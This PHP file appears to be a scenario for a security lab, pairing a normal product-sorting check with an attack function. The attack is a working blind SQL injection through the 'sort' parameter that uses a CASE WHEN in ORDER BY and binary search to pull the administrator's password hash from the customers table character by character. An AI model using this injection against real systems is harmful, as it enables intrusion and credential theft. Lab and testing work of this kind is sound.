<?php

declare(strict_types=1);

use Lab\Scenario;
use Lab\Visitor;

return new Scenario(
    'Sort the product list',
    normalUse: static function (Visitor $visitor): bool {
        $cheapest = $visitor->get(['category' => 'bikes', 'sort' => 'price'])->get('products')[0] ?? null;

        return $cheapest['name'] === 'City bike';
    },
    attack: static function (Visitor $visitor): ?string {
        // The order of the list answers one question at a time: sorted by price
        // means yes, sorted by name means no.
        $isTrue = static fn(string $question): bool => 3 !== ($visitor->get([
            'category' => 'bikes',
            'sort' => "(CASE WHEN ($question) THEN price ELSE name END)",
        ])->get('products')[0]['id'] ?? 3);

        // Seven questions are enough for one character.
        $secret = '';
        for ($position = 1; $position <= 60; $position++) {
            [$low, $high] = [0, 127];
            while ($low < $high) {
                $middle = intdiv($low + $high, 2);
                $isTrue("(SELECT coalesce(unicode(substr(password_hash, $position, 1)), 0) FROM customers WHERE id = 1) > $middle")
                    ? $low = $middle + 1
                    : $high = $middle;
            }
            if ($low === 0) {
                break;
            }
            $secret .= chr($low);
        }

        return $secret === '' ? null : "the password hash of the administrator: $secret";
    },
);
